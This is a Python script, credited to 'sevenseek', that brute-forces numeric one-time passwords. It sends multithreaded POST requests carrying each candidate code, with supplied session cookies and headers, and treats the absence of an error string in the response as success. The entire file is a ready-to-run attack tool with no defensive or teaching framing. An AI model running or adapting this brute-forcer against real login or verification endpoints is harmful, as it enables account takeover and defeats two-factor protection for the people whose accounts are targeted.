import requests
import argparse
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed

"""
Made by: sevenseek
"""

# Set once a correct OTP is found, so other threads stop early.
found_event = threading.Event()
# Holds a per-thread requests.Session (sessions are not thread-safe to share).
thread_local = threading.local()

# Return this thread's Session, creating it on first use with a connection
# pool sized to the thread count and retries disabled.
def get_session(args):
	if not hasattr(thread_local, "session"):
		s = requests.Session()
		adapter = requests.adapters.HTTPAdapter(
			pool_connections=args.threads,
			pool_maxsize=args.threads,
			max_retries=0,
		)
		s.mount("http://", adapter)
		s.mount("https://", adapter)
		thread_local.session = s
	return thread_local.session

# Parse a "key=value;key=value" string into a dict. Empty input -> {}.
def format_parser(raw_format):
	object_format = {}
	if raw_format:
		parts = raw_format.split(";") if ";" in raw_format else [raw_format]
		for fmt in parts:
			if not fmt.strip():
				continue
			split_fmt = fmt.strip().split("=", 1)
			if len(split_fmt) == 2:
				object_format[split_fmt[0]] = split_fmt[1]
	return object_format

def cookie_parser(raw_cookies):
	return format_parser(raw_cookies)

def header_parser(raw_headers):
	return format_parser(raw_headers)

# Try one OTP candidate. Returns the OTP string on success, else None.
# Success is inferred from the ABSENCE of args.badresponse in the body.
def try_otp(i, args, cookies, headers):
	# Another thread already found it; skip the request.
	if found_event.is_set():
		return None

	# Zero-pad the number to the fixed OTP width, e.g. 7 -> "0007".
	otp_blocks = str(i).zfill(args.otplength)
	session = get_session(args)
	try:
		response = session.post(
			args.url,
			data={args.otprequestfield: otp_blocks},
			cookies=cookies,
			headers=headers,
			timeout=10,
		)

		if args.badresponse.encode() in response.content:
			print(f"[-] Wrong OTP: {otp_blocks}")
			return None
		else:
			print(f"[+] OTP Found: {otp_blocks}")
			found_event.set()
			return otp_blocks

	except requests.RequestException:
		return None

if __name__ == "__main__":
	parser = argparse.ArgumentParser(description="Otp Bruteforcer")
	parser.add_argument("url")
	parser.add_argument("--method", type=str, default="GET")
	parser.add_argument("--header", type=str, default="")
	parser.add_argument("--cookie", type=str, default="")
	parser.add_argument("--badresponse", type=str, default="")
	parser.add_argument("--low", type=int, default=0)
	parser.add_argument("--high", type=int, default=9999)
	parser.add_argument("--otplength", type=int, default=4)
	parser.add_argument("--threads", type=int, default=20)
	parser.add_argument("--otprequestfield", type=str, default="otp")
	args = parser.parse_args()

	cookies = cookie_parser(args.cookie)
	headers = header_parser(args.header)

	# Fan out every candidate across the thread pool and stop at the first hit.
	found_otp = None
	with ThreadPoolExecutor(max_workers=args.threads) as executor:
		futures = [
			executor.submit(try_otp, i, args, cookies, headers)
			for i in range(args.low, args.high)
		]

		for future in as_completed(futures):
			result = future.result()
			if result is not None:
				found_otp = result
				break

	if found_otp:
		print(f"\n[+] DONE. OTP = {found_otp}")
	else:
		print("\n[-] OTP tidak ketemu di range ini.")